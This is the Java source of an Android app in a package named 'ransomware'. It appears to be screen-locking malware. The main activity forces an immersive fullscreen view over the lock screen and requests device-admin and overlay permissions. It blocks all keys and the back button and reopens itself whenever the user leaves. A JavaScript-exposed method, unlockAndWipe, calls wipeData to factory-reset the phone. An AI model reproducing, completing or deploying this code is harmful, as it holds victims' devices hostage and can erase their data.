package com.ariel.ransomware;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.webkit.JavascriptInterface;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.view.KeyEvent;
import android.view.View;
import android.view.WindowManager;

public class MainActivity extends Activity {
    private WebView webView;
    private DevicePolicyManager dpm;
    private ComponentName adminComponent;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD);
        
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_FULLSCREEN);

        dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        adminComponent = new ComponentName(this, DeviceAdmin.class);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            if (!Settings.canDrawOverlays(this)) {
                Intent intent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName()));
                startActivity(intent);
            } else {
                startService(new Intent(this, OverlayService.class));
            }
        }

        if (!dpm.isAdminActive(adminComponent)) {
            Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent);
            startActivity(intent);
        }

        webView = new WebView(this);
        webView.getSettings().setJavaScriptEnabled(true);
        webView.getSettings().setDomStorageEnabled(true);
        webView.getSettings().setMediaPlaybackRequiresUserGesture(false); 
        webView.setWebViewClient(new WebViewClient());
        
        webView.addJavascriptInterface(new DeviceInfo(), "AndroidDevice");
        webView.loadUrl("file:///android_asset/index.html");
        setContentView(webView);
    }

    public class DeviceInfo {
        @JavascriptInterface public String getBrand() { return Build.BRAND; }
        @JavascriptInterface public String getModel() { return Build.MODEL; }
        @JavascriptInterface public String getAndroidVersion() { return Build.VERSION.RELEASE; }
        
        @JavascriptInterface 
        public void unlockAndWipe() {
            runOnUiThread(() -> {
                try {
                    // Matiin overlay & lock service
                    stopService(new Intent(MainActivity.this, OverlayService.class));
                    
                    // Wipe & Uninstall
                    if (dpm.isAdminActive(adminComponent)) {
                        dpm.wipeData(0); 
                    } else {
                        Intent uninstallIntent = new Intent(Intent.ACTION_DELETE);
                        uninstallIntent.setData(Uri.parse("package:" + getPackageName()));
                        startActivity(uninstallIntent);
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                }
                
                // Paksa Exit Total Tanpa Jeda
                finishAffinity();
                System.exit(0);
            });
        }
    }

    @Override
    public boolean onKeyDown(int keyCode, KeyEvent event) {
        return true; 
    }

    @Override
    public void onBackPressed() {
    }

    @Override
    protected void onPause() {
        super.onPause();
        Intent intent = new Intent(this, MainActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(intent);
    }

    @Override
    protected void onUserLeaveHint() {
        super.onUserLeaveHint();
        Intent intent = new Intent(this, MainActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(intent);
    }
}
